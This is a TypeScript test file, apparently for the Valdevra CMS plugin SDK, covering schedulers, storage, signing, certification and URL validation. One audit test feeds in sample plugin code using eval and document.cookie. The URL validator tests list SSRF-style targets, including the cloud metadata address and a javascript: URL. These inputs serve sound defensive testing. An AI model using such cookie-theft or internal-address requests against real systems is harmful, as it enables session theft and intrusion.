  const receivedPings: number[] = [];
  const watchedLabels: string[] = [];

  const plugin = defineValdevraPlugin({
    manifest: {
      id: 'pro-v2-runtime-test',
      name: 'Pro v2 Runtime Test',
      version: '1.0.0',
      author: 'QA',
      description: 'Exercises scheduler, tokens, pagination, duplicate, restoreRevision, and watch.',
      permissions: [
        'content:read',
        'content:write',
        'services:register',
        'services:consume',
        'hooks:read',
        'hooks:write',
        'settings:read',
        'settings:write',
      ],
    },
    settings: {
      title: 'Pro v2 Config',
      schema: z.object({ label: z.string() }),
      defaults: { label: 'initial' },
    },
    onActivate: async (api) => {
      capturedApi = api;
      api.services.registerToken(SlugToken, {
        make: (s) => api.security.slugify(s, { leadingSlash: true }),
      });
      api.events.onToken(PingToken, (payload) => {
        receivedPings.push(payload.seq);
      });
      api.events.onceToken(PingToken, (payload) => {
        receivedPings.push(payload.seq * 100);
      });
      api.settings.watch<{ label: string }>((next) => {
        watchedLabels.push(next.label);
      });
      api.scheduler.setTimeout(() => {
        timerFired = true;
      }, 10, 'fast-warmup');
      api.scheduler.setInterval(() => {
        // Error containment verified below; long interval stays pending until deactivation
      }, 60_000, 'bg-heartbeat');
    },
  });

  kernel.registerPlugin(plugin);
  await kernel.activatePlugin(plugin.manifest.id);
  assert.ok(capturedApi);
  const api = capturedApi as ValdevraPluginAPI;

  try {
    // Wait for fast timeout
    await new Promise((r) => globalThis.setTimeout(r, 35));
    assert.equal(timerFired, true);
    assert.equal(api.scheduler.activeCount(), 1);

    // Enforce 25-timer concurrency cap
    const extraCancels: Array<() => void> = [];
    for (let i = 1; i < PLUGIN_SCHEDULER_MAX_TIMERS; i += 1) {
      extraCancels.push(api.scheduler.setInterval(() => {}, 60_000, `extra-${i}`));
    }
    assert.equal(api.scheduler.activeCount(), PLUGIN_SCHEDULER_MAX_TIMERS);
    assert.throws(
      () => api.scheduler.setTimeout(() => {}, 60_000, 'overflow'),
      (err: unknown) => err instanceof ValdevraError && err.code === VALDEVRA_ERROR_CODES.SCHEDULER_LIMIT_EXCEEDED
    );
    for (const cancel of extraCancels) cancel();
    assert.equal(api.scheduler.activeCount(), 1);

    // Typed service & event tokens
    const svc = api.services.requireToken(SlugToken);
    assert.equal(svc.make('Hello World!'), '/hello-world');
    assert.equal(api.services.getToken(MissingToken), undefined);
    assert.throws(
      () => api.services.requireToken(MissingToken),
      (err: unknown) => err instanceof ValdevraError && err.code === VALDEVRA_ERROR_CODES.NOT_FOUND
    );
    await api.events.emitToken(PingToken, { seq: 1 });
    await api.events.emitToken(PingToken, { seq: 2 });
    assert.deepEqual(receivedPings, [1, 100, 2]);

    // Reactive settings.watch
    await api.settings.update({ label: 'updated-live' });
    assert.deepEqual(watchedLabels, ['updated-live']);

    // Content duplicate, revision rollback, and paginated sorted query
    const created = await api.content.save({
      typeId: 'post',
      title: 'Original Title v1',
      slug: '/original-title-v1',
      status: 'draft',
    });
    await api.content.save({
      ...created,
      title: 'Edited Title v2',
    });
    const revs = await api.content.listRevisions(created.id);
    const v1Rev = revs.find((r) => r.title === 'Original Title v1');
    assert.ok(v1Rev, 'Expected v1 revision snapshot to be present');
    const restored = await api.content.restoreRevision(created.id, v1Rev.id);
    assert.equal(restored.title, 'Original Title v1');

    const duplicated = await api.content.duplicate(created.id, { title: 'Duplicated Entry' });
    assert.equal(duplicated.status, 'draft');
    assert.notEqual(duplicated.id, created.id);
    assert.ok(duplicated.slug.endsWith('-copy'));

    const page1 = await api.content.queryPaginated('post', {
      page: 1,
      pageSize: 2,
      sortBy: 'title',
      sortOrder: 'asc',
    });
    assert.equal(page1.page, 1);
    assert.equal(page1.pageSize, 2);
    assert.ok(page1.total >= 3);
    assert.equal(page1.items.length, 2);
    assert.equal(page1.hasNextPage, true);
    assert.equal(page1.hasPrevPage, false);
  } finally {
    // Disabling plugin automatically cancels remaining interval timers
    await kernel.deactivatePlugin(plugin.manifest.id);
  }
  assert.equal(api.scheduler.activeCount(), 0);

  // Zero-core mock harness parity check for scheduler, pagination, duplicate, restoreRevision, watch
  const mock = createMockPluginAPI({
    pluginId: 'mock-v2',
    permissions: ['content:read', 'content:write', 'settings:read', 'settings:write', 'hooks:read'],
  });
  const mockWatched: string[] = [];
  mock.api.settings.watch<{ mode: string }>((s) => { mockWatched.push(s.mode); });
  await mock.api.settings.update({ mode: 'pro' });
  assert.deepEqual(mockWatched, ['pro']);
  mock.api.scheduler.setInterval(() => {}, 60_000, 'mock-timer');
  assert.equal(mock.api.scheduler.activeCount(), 1);
  const e1 = await mock.api.content.save({ typeId: 'post', title: 'Alpha', slug: '/alpha' });
  await mock.api.content.save({ ...e1, title: 'Alpha v2' });
  const mRevs = await mock.api.content.listRevisions(e1.id);
  const mRestored = await mock.api.content.restoreRevision(e1.id, mRevs[0]!.id);
  assert.equal(mRestored.title, 'Alpha');
  const dupMock = await mock.api.content.duplicate(e1.id);
  assert.equal(dupMock.slug, '/alpha-copy');
  const mPage = await mock.api.content.queryPaginated('post', { page: 1, pageSize: 1 });
  assert.equal(mPage.total, 2);
  assert.equal(mPage.totalPages, 2);
  mock.disposeAll();
  assert.equal(mock.api.scheduler.activeCount(), 0);
});

test('Static permission auditor, SHA-256 package integrity, OpenAPI 3.1 spec, and llms.txt work deterministically', async () => {
  // Clean least-privilege plugin scores 100 / A / low risk (and ignores comments)
  const cleanSrc = `
    // eval('commented out should not trigger')
    /* document.cookie in block comment */
    export async function onActivate(api) {
      await api.content.queryPaginated('post', { page: 1, pageSize: 5 });
      api.scheduler.setInterval(() => api.logger.info('ok'), 60000);
    }
  `;
  const cleanReport = auditPluginSourceCode(cleanSrc, ['content:read']);
  assert.equal(cleanReport.valid, true);
  assert.equal(cleanReport.score, 100);
  assert.equal(cleanReport.grade, 'A');
  assert.equal(cleanReport.riskLevel, 'low');
  assert.deepEqual(cleanReport.missingPermissions, []);
  assert.deepEqual(cleanReport.unusedPermissions, []);

  // Missing + unused permissions detected accurately
  const permBugSrc = `
    export async function onActivate(api) {
      await api.content.duplicate('post-1');
      await api.storage.set('k', 1);
      await api.events.emitToken(MyEvent, { ok: true });
    }
  `;
  const permReport = auditPluginSourceCode(permBugSrc, ['content:read', 'menus:write']);
  assert.equal(permReport.valid, false);
  assert.deepEqual(permReport.missingPermissions, ['content:write', 'hooks:write', 'storage:write']);
  assert.deepEqual(permReport.unusedPermissions, ['menus:write']);

  // Unsafe patterns drop risk to high
  const unsafeSrc = `
    import { kernel } from '@/src/core/kernel';
    export function onActivate() {
      setInterval(() => eval('1+1'), 1000);
      return document.cookie + kernel;
    }
  `;
  const unsafeReport = auditPluginSourceCode(unsafeSrc, []);
  assert.equal(unsafeReport.valid, false);
  assert.equal(unsafeReport.riskLevel, 'high');
  assert.ok(unsafeReport.findings.some((f) => f.id === 'no-eval'));
  assert.ok(unsafeReport.findings.some((f) => f.id === 'no-core-import'));
  assert.ok(unsafeReport.findings.some((f) => f.id === 'no-raw-timers'));
  assert.ok(unsafeReport.findings.some((f) => f.id === 'no-document-cookie'));

  // Canonical SHA-256 package integrity ignores key ordering and $schema/integrity metadata
  const pkgA = { b: 2, a: { y: true, x: 'hello' }, $schema: './package.schema.json' };
  const pkgB = { a: { x: 'hello', y: true }, b: 2, integrity: 'ignored' };
  const digestA = await computePackageIntegrity(pkgA);
  const digestB = await computePackageIntegrity(pkgB);
  assert.equal(digestA, digestB);
  assert.ok(digestA.startsWith('sha256-') && digestA.length === 71);
  assert.equal((await verifyPackageIntegrity(pkgB, digestA)).valid, true);
  assert.equal((await verifyPackageIntegrity({ ...pkgB, b: 3 }, digestA)).valid, false);

  // Local-only SDK contract spec & llms.txt index (zero external backend HTTP endpoints)
  const openapi = buildSdkOpenApiSpec();
  assert.equal(openapi.openapi, '3.1.0');
  assert.deepEqual(openapi.paths, {});
  const openapiJson = JSON.stringify(openapi);
  assert.ok(!openapiJson.includes('/api/sdk/reference'));
  assert.ok(!openapiJson.includes('/api/extensions/validate'));
  assert.ok(openapiJson.includes('local-only-internal-sdk'));
  assert.ok(openapiJson.includes('deny-by-default-visual-settings-allowlist-only'));
  assert.ok(openapiJson.includes('verifyExtensionBeforeInstall'));
  assert.ok(openapiJson.includes('auditPluginSourceCode'));
  assert.ok(openapiJson.includes('auditThemeTokens'));

  const llmsTxt = buildSdkLlmsTxt();
  assert.ok(llmsTxt.includes(`@cmsvaldevra/sdk v${API_VERSION}`));
  assert.ok(llmsTxt.includes('api.scheduler'));
  assert.ok(llmsTxt.includes('auditPluginSourceCode'));
  assert.ok(llmsTxt.includes('auditThemeTokens'));
  assert.ok(llmsTxt.includes('ZERO external backend HTTP API routes'));
  assert.ok(!llmsTxt.includes('/api/extensions/validate'));
});

test('Typed storage keys, atomic storage.update, runtime introspection/diagnostics, and scoped rate limiter work in kernel & mock harness', async () => {
  const CursorKey = defineTypedStorageKey(
    'sync_cursor',
    z.object({ cursor: z.string().min(1), count: z.number().int().nonnegative() }),
    { cursor: 'init', count: 0 }
  );

  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  await kernel.boot();
  let capturedApi: ValdevraPluginAPI | null = null;

  const plugin = defineValdevraPlugin({
    manifest: {
      id: 'pro-v3-storage-diag',
      name: 'Pro v3 Storage Diag',
      version: '1.0.0',
      author: 'QA',
      description: 'Verifies typed storage, atomic update, diagnostics, and rate limiting.',
      permissions: ['storage:read', 'storage:write'],
    },
    onActivate: async (api) => {
      capturedApi = api;
    },
  });

  kernel.registerPlugin(plugin);
  await kernel.activatePlugin(plugin.manifest.id);
  assert.ok(capturedApi);
  const api = capturedApi as ValdevraPluginAPI;

  try {
    // Missing key returns defaultValue & has() returns false
    assert.equal(await api.storage.has(CursorKey.key), false);
    assert.deepEqual(await api.storage.getTyped(CursorKey), { cursor: 'init', count: 0 });

    // Invalid payload throws ValdevraValidationError
    await assert.rejects(
      () => api.storage.setTyped(CursorKey, { cursor: '', count: -5 }),
      (err: unknown) =>
        err instanceof ValdevraValidationError && err.code === VALDEVRA_ERROR_CODES.VALIDATION_ERROR
    );

    // Valid write & read
    const written = await api.storage.setTyped(CursorKey, { cursor: 'batch-7', count: 12 });
    assert.deepEqual(written, { cursor: 'batch-7', count: 12 });
    assert.equal(await api.storage.has(CursorKey.key), true);
    assert.deepEqual(await api.storage.getTyped(CursorKey), { cursor: 'batch-7', count: 12 });

    // Corrupt raw value falls back safely to defaultValue without crashing
    await api.storage.set(CursorKey.key, { broken: true });
    assert.deepEqual(await api.storage.getTyped(CursorKey), { cursor: 'init', count: 0 });

    // Atomic read-modify-write update
    const r1 = await api.storage.update<number>('runs', (cur) => (cur ?? 0) + 1, 0);
    const r2 = await api.storage.update<number>('runs', (cur) => (cur ?? 0) + 5, 0);
    assert.equal(r1, 1);
    assert.equal(r2, 6);

    // Runtime permission introspection & diagnostics
    assert.equal(api.runtime.hasPermission('storage:read'), true);
    assert.equal(api.runtime.hasPermission('content:write'), false);
    assert.deepEqual([...api.runtime.getPermissions()].sort(), ['storage:read', 'storage:write']);
    const diag = api.runtime.getDiagnostics();
    assert.equal(diag.pluginId, 'pro-v3-storage-diag');
    assert.equal(diag.apiVersion, API_VERSION);
    assert.ok(diag.storageUsedBytes !== null && diag.storageUsedBytes > 0);
    assert.equal(diag.storageMaxBytes, PLUGIN_STORAGE_MAX_BYTES);
    assert.equal(diag.activeTimerCount, 0);

    // Scoped rate limiter via api.security.createRateLimiter
    const limiter = api.security.createRateLimiter({ maxRequests: 2, windowMs: 60_000 });
    assert.equal(limiter.consume('hook').allowed, true);
    assert.equal(limiter.assert('hook').remaining, 0);
    assert.throws(
      () => limiter.assert('hook'),
      (err: unknown) => err instanceof ValdevraError && err.code === VALDEVRA_ERROR_CODES.RATE_LIMITED
    );
    assert.equal(limiter.consume('other-bucket').allowed, true);
  } finally {
    await kernel.deactivatePlugin(plugin.manifest.id);
  }

  // Zero-core mock harness parity + permission checks
  const readOnlyMock = createMockPluginAPI({
    pluginId: 'mock-ro',
    permissions: ['storage:read'],
  });
  assert.equal(await readOnlyMock.api.storage.has('x'), false);
  await assert.rejects(
    () => readOnlyMock.api.storage.update('x', (c) => (c as number | null) ?? 1),
    (err: unknown) => err instanceof ValdevraPermissionError
  );
  const fullMock = createMockPluginAPI({
    pluginId: 'mock-rw',
    permissions: ['storage:read', 'storage:write'],
  });
  await fullMock.api.storage.setTyped(CursorKey, { cursor: 'mock-1', count: 3 });
  assert.equal(await fullMock.api.storage.has(CursorKey.key), true);
  assert.equal(await fullMock.api.storage.update<number>('hits', (c) => (c ?? 0) + 10, 0), 10);
  assert.equal(fullMock.api.runtime.hasPermission('storage:write'), true);
  assert.ok((fullMock.api.runtime.getDiagnostics().storageUsedBytes ?? 0) > 0);
  const noStorageMock = createMockPluginAPI({ pluginId: 'mock-none', permissions: [] });
  assert.equal(noStorageMock.api.runtime.getDiagnostics().storageUsedBytes, null);

  // Static permission auditor detects update(), getTyped(), setTyped(), has()
  const auditRes = auditPluginSourceCode(
    `export async function onActivate(api) {
      await api.storage.update('k', (v) => v);
      await api.storage.getTyped(CursorKey);
    }`,
    ['storage:read']
  );
  assert.equal(auditRes.valid, false);
  assert.deepEqual(auditRes.missingPermissions, ['storage:write']);
});

test('WCAG 2.1 theme token auditor, rate limiter window, withRetry, plugin DAG resolver, and reading time work deterministically', async () => {
  // Deterministic WCAG contrast ratio
  assert.equal(getContrastRatio('#000000', '#FFFFFF'), 21);
  assert.equal(getContrastRatio('#fff', '#000'), 21);
  assert.equal(getContrastRatio('rgb(15, 23, 42)', '#FFFFFF'), 17.85);
  assert.equal(getContrastRatio('not-a-color', '#FFFFFF'), null);

  const lightTokens = {
    colors: {
      background: '#FAF9F6',
      surface: '#FFFFFF',
      surfaceMuted: '#F1F5F9',
      text: '#0F172A',
      textMuted: '#475569',
      border: '#CBD5E1',
      accent: '#0F172A',
      accentText: '#FFFFFF',
    },
    typography: {
      displayFont: 'Georgia, serif',
      bodyFont: 'Inter, system-ui, sans-serif',
      monoFont: 'JetBrains Mono, monospace',
    },
    spacing: { containerMax: '1200px', sectionGap: '3rem' },
    radii: { card: '0.5rem', button: '0.375rem' },
  };
  const cssVars = themeTokensToCssVars(lightTokens);
  assert.equal(Object.keys(cssVars).length, 15);
  assert.equal(cssVars['--valdevra-bg'], '#FAF9F6');
  const cssBlock = formatThemeTokensCssBlock(lightTokens);
  assert.ok(cssBlock.includes('[data-valdevra-surface="frontend"]'));
  assert.ok(cssBlock.includes('--valdevra-accent: #0F172A;'));

  const lightReport = auditThemeTokens(lightTokens, { expectDarkMode: false });
  assert.equal(lightReport.valid, true);
  assert.equal(lightReport.score, 100);
  assert.equal(lightReport.grade, 'A');
  assert.equal(lightReport.paletteMode, 'light');

  const brokenReport = auditThemeTokens({
    ...lightTokens,
    colors: {
      ...lightTokens.colors,
      text: '#CBD5E1',
      accent: '#FACC15',
      accentText: '#FFFFFF',
    },
    typography: {
      ...lightTokens.typography,
      displayFont: 'CustomWithoutFallback',
    },
  });
  assert.equal(brokenReport.valid, false);
  assert.ok(brokenReport.score < 65);
  assert.ok(brokenReport.findings.some((f) => f.category === 'contrast'));
  assert.ok(brokenReport.findings.some((f) => f.category === 'typography'));

  // Sliding-window rate limiter with synthetic clock
  let now = 1000;
  const rl = createRateLimiter({ maxRequests: 2, windowMs: 500, now: () => now });
  assert.equal(rl.consume('a').allowed, true);
  assert.equal(rl.consume('a').allowed, true);
  assert.equal(rl.consume('a').allowed, false);
  assert.equal(rl.remaining('a'), 0);
  now = 1600;
  assert.equal(rl.remaining('a'), 2);
  assert.equal(rl.consume('a').allowed, true);

  // withRetry recovers on transient failure & honors shouldRetry + AbortSignal
  let tries = 0;
  const ok = await withRetry(
    () => {
      tries += 1;
      if (tries < 3) throw new Error('temporary');
      return 'done';
    },
    { maxAttempts: 4, baseDelayMs: 1 }
  );
  assert.equal(ok, 'done');
  assert.equal(tries, 3);

  const ac = new AbortController();
  ac.abort();
  await assert.rejects(() => withRetry(() => 'never', { signal: ac.signal }));

  // Plugin dependency graph topological sort, missing dep, SemVer mismatch, and cycle detection
  const validDag = resolvePluginLoadOrder([
    { id: 'invoices', version: '1.0.0', dependencies: { stripe: '^1.0.0' } },
    { id: 'stripe', version: '1.0.0', dependencies: { core: '^1.0.0' } },
    { id: 'core', version: '1.2.0' },
  ]);
  assert.equal(validDag.valid, true);
  assert.deepEqual(validDag.order, ['core', 'stripe', 'invoices']);

  const missingDag = resolvePluginLoadOrder([
    { id: 'addon', version: '1.0.0', dependencies: { nonexistent: '^1.0.0' } },
  ]);
  assert.equal(missingDag.valid, false);
  assert.equal(missingDag.issues[0]?.code, VALDEVRA_ERROR_CODES.DEPENDENCY_MISSING);

  const cyclicDag = resolvePluginLoadOrder([
    { id: 'alpha', version: '1.0.0', dependencies: { beta: '^1.0.0' } },
    { id: 'beta', version: '1.0.0', dependencies: { alpha: '^1.0.0' } },
  ]);
  assert.equal(cyclicDag.valid, false);
  assert.equal(cyclicDag.cycles.length, 1);
  assert.equal(cyclicDag.issues[0]?.code, VALDEVRA_ERROR_CODES.CIRCULAR_DEPENDENCY);

  // Block plain-text extraction & reading time
  const blocks = [
    { id: 'b1', type: 'paragraph', data: { html: '<p>Hello <strong>ValdevraCMS Pro</strong> world.</p>', url: 'https://ignored.test' } },
    { id: 'b2', type: 'quote', data: { text: 'word '.repeat(250).trim() } },
  ];
  const plain = extractPlainTextFromBlocks(blocks, 28);
  assert.ok(plain.endsWith('…'));
  assert.ok(!plain.includes('ignored.test'));
  const rt = computeReadingTime(blocks, { wordsPerMinute: 200 });
  assert.equal(rt.words, 254);
  assert.equal(rt.minutes, 2);
  assert.equal(rt.label, '2 min read');
});

test('Pro SDK v3 runtime delivers bounded api.jobs queue, HMAC-SHA256 webhook & package signing, and 6-gate release certification', async () => {
  // 1. Standalone createScopedTaskQueue enforces concurrency & queue-full cap
  let inFlight = 0;
  let peakInFlight = 0;
  const smallQueue = createScopedTaskQueue({ pluginId: 'queue-unit', concurrency: 2, maxQueued: 4 });
  const handles = [1, 2, 3, 4].map((n) =>
    smallQueue.api.enqueue(async () => {
      inFlight += 1;
      peakInFlight = Math.max(peakInFlight, inFlight);
      await new Promise((r) => setTimeout(r, 15));
      inFlight -= 1;
      return n * 10;
    })
  );
  assert.throws(
    () => smallQueue.api.enqueue(() => 'overflow'),
    (err: unknown) => err instanceof ValdevraError && err.code === VALDEVRA_ERROR_CODES.JOB_QUEUE_FULL
  );
  const results = await Promise.all(handles.map((h) => h.promise));
  assert.deepEqual(results, [10, 20, 30, 40]);
  assert.equal(peakInFlight, 2);
  assert.equal(smallQueue.api.stats().completed, 4);

  // 2. Live kernel api.jobs retries transient failure & auto-cancels pending work on deactivate
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  await kernel.boot();

  let capturedApi: ValdevraPluginAPI | null = null;
  const plugin = defineValdevraPlugin({
    manifest: {
      id: 'acme-jobs-worker',
      name: 'Acme Jobs Worker',
      version: '1.0.0',
      author: 'QA Studio',
      description: 'Exercises scoped api.jobs, diagnostics.jobStats, and webhook HMAC.',
      permissions: [],
    },
    onActivate: (api) => {
      capturedApi = api;
    },
  });
  kernel.registerPlugin(plugin);
  await kernel.activatePlugin(plugin.manifest.id);

  let pendingDeactivateRejection: Promise<unknown> | null = null;
  let abortedOnDeactivate = false;
  try {
    assert.ok(capturedApi);
    const api = capturedApi as ValdevraPluginAPI;
    assert.equal(api.jobs.maxQueued, PLUGIN_JOBS_MAX_QUEUED);
    assert.equal(api.jobs.concurrency, PLUGIN_JOBS_DEFAULT_CONCURRENCY);

    const retried = api.jobs.enqueue(
      ({ attempt }) => {
        if (attempt < 2) throw new Error('transient');
        return `ok-attempt-${attempt}`;
      },
      { label: 'retry-job', maxAttempts: 3, baseDelayMs: 2 }
    );
    assert.equal(await retried.promise, 'ok-attempt-2');

    // Manual cancellation
    const manualJob = api.jobs.enqueue(
      async () => {
        await new Promise((r) => setTimeout(r, 150));
        return 'late';
      },
      { label: 'manual-cancel' }
    );
    const manualReject = assert.rejects(
      () => manualJob.promise,
      (err: unknown) => err instanceof ValdevraError && err.code === VALDEVRA_ERROR_CODES.JOB_CANCELLED
    );
    assert.equal(manualJob.cancel(), true);
    await manualReject;

    // Enqueue a running task that must be cancelled on plugin deactivation
    const longJob = api.jobs.enqueue(
      async ({ signal }) => {
        signal.addEventListener('abort', () => {
          abortedOnDeactivate = true;
        });
        await new Promise((r) => setTimeout(r, 250));
        return 'never';
      },
      { label: 'deactivate-target' }
    );
    pendingDeactivateRejection = longJob.promise.catch((err: unknown) => err);

    const diagBefore = api.runtime.getDiagnostics();
    assert.equal(diagBefore.jobStats.completed, 1);
    assert.equal(diagBefore.jobStats.cancelled, 1);
    assert.equal(diagBefore.jobStats.running, 1);
  } finally {
    await kernel.deactivatePlugin(plugin.manifest.id);
  }

  const deactErr = await pendingDeactivateRejection;
  assert.ok(deactErr instanceof ValdevraError && deactErr.code === VALDEVRA_ERROR_CODES.JOB_CANCELLED);
  assert.equal(abortedOnDeactivate, true);

  // 3. Mock harness parity + disposeAll cancels active jobs
  const mock = createMockPluginAPI({ pluginId: 'mock-jobs', permissions: [] });
  const mockJob = mock.api.jobs.enqueue(
    async () => {
      await new Promise((r) => setTimeout(r, 200));
      return 'x';
    },
    { label: 'mock-long' }
  );
  const mockErrPromise = mockJob.promise.catch((err: unknown) => err);
  const disposedTotal = mock.disposeAll();
  assert.ok(disposedTotal >= 1);
  const mockErr = await mockErrPromise;
  assert.ok(mockErr instanceof ValdevraError && mockErr.code === VALDEVRA_ERROR_CODES.JOB_CANCELLED);
  assert.equal(mock.api.runtime.getDiagnostics().jobStats.cancelled, 1);

  // 4. Constant-time helper & Web Crypto HMAC-SHA256 webhook signing + replay window
  assert.equal(timingSafeEqualHex('abcd', 'abcd'), true);
  assert.equal(timingSafeEqualHex('abcd', 'abce'), false);
  assert.equal(timingSafeEqualHex('', ''), false);

  const testSecret = 'ephemeral-unit-test-key-' + Date.now();
  const wrongSecret = 'different-unit-test-key-' + Date.now();
  const hookBody = { event: 'entry.published', entryId: 'post-99' };
  const signedHook = await signWebhookPayload(hookBody, testSecret, { timestamp: 1_700_000_000 });
  assert.ok(signedHook.header.startsWith('t=1700000000,v1='));

  const okHook = await verifyWebhookSignature(hookBody, signedHook.header, testSecret, {
    nowSeconds: 1_700_000_050,
    toleranceSeconds: 300,
  });
  assert.equal(okHook.valid, true);

  const tamperedHook = await verifyWebhookSignature(
    { event: 'entry.published', entryId: 'post-100' },
    signedHook.header,
    testSecret,
    { nowSeconds: 1_700_000_050 }
  );
  assert.equal(tamperedHook.valid, false);

  const expiredHook = await verifyWebhookSignature(hookBody, signedHook.header, testSecret, {
    nowSeconds: 1_700_000_999,
    toleranceSeconds: 300,
  });
  assert.equal(expiredHook.valid, false);

  // 5. External package publisher signing & tampering check
  const samplePkg = createStarterExternalPluginPackage({
    id: 'signed-acme-plugin',
    name: 'Signed Acme Plugin',
    author: 'Acme Engineering',
  });
  const envelope = await signExtensionPackage(samplePkg, testSecret, {
    publisherId: 'acme-engineering',
    keyId: 'k-2026',
  });
  assert.equal(envelope.algorithm, 'hmac-sha256');
  const verifiedPkg = await verifyExtensionPackageSignature(samplePkg, envelope, testSecret);
  assert.equal(verifiedPkg.valid, true);
  assert.equal(verifiedPkg.digestMatches, true);
  assert.equal(verifiedPkg.signatureMatches, true);

  const wrongSecretVerify = await verifyExtensionPackageSignature(samplePkg, envelope, wrongSecret);
  assert.equal(wrongSecretVerify.valid, false);
  assert.equal(wrongSecretVerify.digestMatches, true);
  assert.equal(wrongSecretVerify.signatureMatches, false);

  const mutatedPkg = {
    ...samplePkg,
    manifest: { ...samplePkg.manifest, version: '9.9.9' },
  };
  const mutatedVerify = await verifyExtensionPackageSignature(mutatedPkg, envelope, testSecret);
  assert.equal(mutatedVerify.valid, false);
  assert.equal(mutatedVerify.digestMatches, false);

  // 6. 6-gate release certifier (signed certified, unsigned warning, cyclic failure, certified dark theme)
  const signedCert = await certifyExternalExtension({
    kind: 'plugin',
    packagePayload: samplePkg,
    dependencyManifests: [
      { id: 'signed-acme-plugin', version: '1.0.0', dependencies: { 'acme-core': '^1.0.0' } },
      { id: 'acme-core', version: '1.2.0' },
    ],
    signatureEnvelope: envelope,
    verificationSecret: testSecret,
  });
  assert.equal(signedCert.status, 'certified');
  assert.equal(signedCert.valid, true);
  assert.equal(signedCert.score, 100);
  assert.equal(signedCert.grade, 'A');
  assert.equal(signedCert.signatureStatus, 'verified');
  assert.equal(signedCert.gates.length, 6);

  const unsignedCert = await certifyExternalExtension({
    kind: 'plugin',
    packagePayload: samplePkg,
  });
  assert.equal(unsignedCert.status, 'certified-with-warnings');
  assert.equal(unsignedCert.valid, true);
  assert.equal(unsignedCert.signatureStatus, 'unsigned');

  const cyclicCert = await certifyExternalExtension({
    kind: 'plugin',
    packagePayload: samplePkg,
    dependencyManifests: [
      { id: 'signed-acme-plugin', version: '1.0.0', dependencies: { peer: '^1.0.0' } },
      { id: 'peer', version: '1.0.0', dependencies: { 'signed-acme-plugin': '^1.0.0' } },
    ],
  });
  assert.equal(cyclicCert.status, 'failed');
  assert.equal(cyclicCert.valid, false);

  const darkThemeBase = createStarterExternalThemePackage({
    id: 'obsidian-press',
    name: 'Obsidian Press',
    author: 'QA Foundry',
  });
  const darkThemePkg = {
    ...darkThemeBase,
    manifest: {
      ...darkThemeBase.manifest,
      supports: { ...darkThemeBase.manifest.supports, darkMode: true },
    },
    tokens: {
      ...darkThemeBase.tokens,
      colors: {
        background: '#0B1120',
        surface: '#111827',
        surfaceMuted: '#1E293B',
        text: '#F8FAFC',
        textMuted: '#CBD5E1',
        border: '#334155',
        accent: '#38BDF8',
        accentText: '#0B1120',
      },
      typography: {
        displayFont: 'Plus Jakarta Sans, system-ui, sans-serif',
        bodyFont: 'Plus Jakarta Sans, system-ui, sans-serif',
        monoFont: 'JetBrains Mono, monospace',
      },
    },
  };
  const themeEnv = await signExtensionPackage(darkThemePkg, testSecret, {
    publisherId: 'qa-foundry',
  });
  const themeCert = await certifyExternalExtension({
    kind: 'theme',
    packagePayload: darkThemePkg,
    signatureEnvelope: themeEnv,
    verificationSecret: testSecret,
  });
  assert.equal(themeCert.status, 'certified');
  assert.equal(themeCert.score, 100);

  // 7. Local-only CI workflow & SDK contract / llms.txt sync (zero backend HTTP APIs)
  const yml = buildGithubActionsCiWorkflow({ kind: 'plugin', packageFile: 'acme.valdevra.json' });
  assert.ok(!yml.includes('/api/extensions/validate'));
  assert.ok(yml.includes('verifyExtensionBeforeInstall'));
  assert.ok(yml.includes('acme.valdevra.json'));
  assert.ok(JSON.stringify(buildSdkOpenApiSpec()).includes('certifyExternalExtension'));
  assert.ok(JSON.stringify(buildSdkOpenApiSpec()).includes('sandbox-dry-run'));
  assert.ok(buildSdkLlmsTxt().includes('api.jobs'));
  assert.ok(VALDEVRA_SDK_TYPE_CONTRACTS.includes('readonly jobs:'));
  assert.ok(VALDEVRA_SDK_TYPE_CONTRACTS.includes('certifyExternalExtension'));
  assert.ok(VALDEVRA_SDK_TYPE_CONTRACTS.includes('getAllowedExternalApis'));
  assert.ok(VALDEVRA_SDK_TYPE_CONTRACTS.includes('isExternalApiAllowed'));
});

test('Zero backend HTTP API routes, visual Settings external API allowlist, network code auditor, 6-gate pre-install verifier, and rollback', async () => {
  // 1. Confirm zero backend /app/api/* routes exist
  const appApiDir = path.resolve(process.cwd(), 'app/api');
  assert.equal(fs.existsSync(appApiDir), false, 'app/api directory must not exist');

  // 2. Strict HTTPS public URL validator blocks unsafe / local / private targets
  assert.equal(isSafeExternalApiUrl('https://api.stripe.com/v1'), true);
  assert.equal(isSafeExternalApiUrl('https://feeds.example.org/news'), true);
  assert.equal(isSafeExternalApiUrl('http://api.example.com/v1'), false);
  assert.equal(isSafeExternalApiUrl('javascript:alert(1)'), false);
  assert.equal(isSafeExternalApiUrl('https://user:pass@api.example.com/v1'), false);
  assert.equal(isSafeExternalApiUrl('https://localhost:8443/v1'), false);
  assert.equal(isSafeExternalApiUrl('https://127.0.0.1/v1'), false);
  assert.equal(isSafeExternalApiUrl('https://10.0.0.5/v1'), false);
  assert.equal(isSafeExternalApiUrl('https://172.16.0.1/v1'), false);
  assert.equal(isSafeExternalApiUrl('https://192.168.1.10/v1'), false);
  assert.equal(isSafeExternalApiUrl('https://169.254.169.254/latest/meta-data'), false);
  assert.equal(isSafeExternalApiUrl('https://[::1]/v1'), false);
  assert.equal(isSafeExternalApiUrl('https://service.local/v1'), false);
  assert.equal(isSafeExternalApiUrl('https://db.internal/v1'), false);
  assert.equal(isSafeExternalApiUrl('https://intranet/v1'), false);

  // 3. Visual Settings External API allowlist is empty by default & RBAC-protected
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  await kernel.boot();
  assert.deepEqual(kernel.listExternalApis(), []);
  assert.equal(kernel.isExternalApiAllowed('https://api.example.com/v1/posts'), false);
  assert.equal(isUrlAllowedByExternalApis('https://api.example.com/v1/posts', []), false);

  // Reject unsafe URL via kernel
  const badAdd = await kernel.addExternalApi({
    name: 'Local Server',
    baseUrl: 'http://localhost:8080',
    allowedMethods: ['GET'],
  });
  assert.equal(badAdd.ok, false);

  // Add valid HTTPS endpoint visually as SuperAdmin
  const added = await kernel.addExternalApi({
    name: 'Editorial Feed API',
    baseUrl: 'https://api.example.com/v1/',
    allowedMethods: ['GET', 'POST'],
    description: 'Approved feed endpoint',
  });
  if (!added.ok) {
    assert.fail(added.error);
  }
  assert.equal(added.entry.baseUrl, 'https://api.example.com/v1');
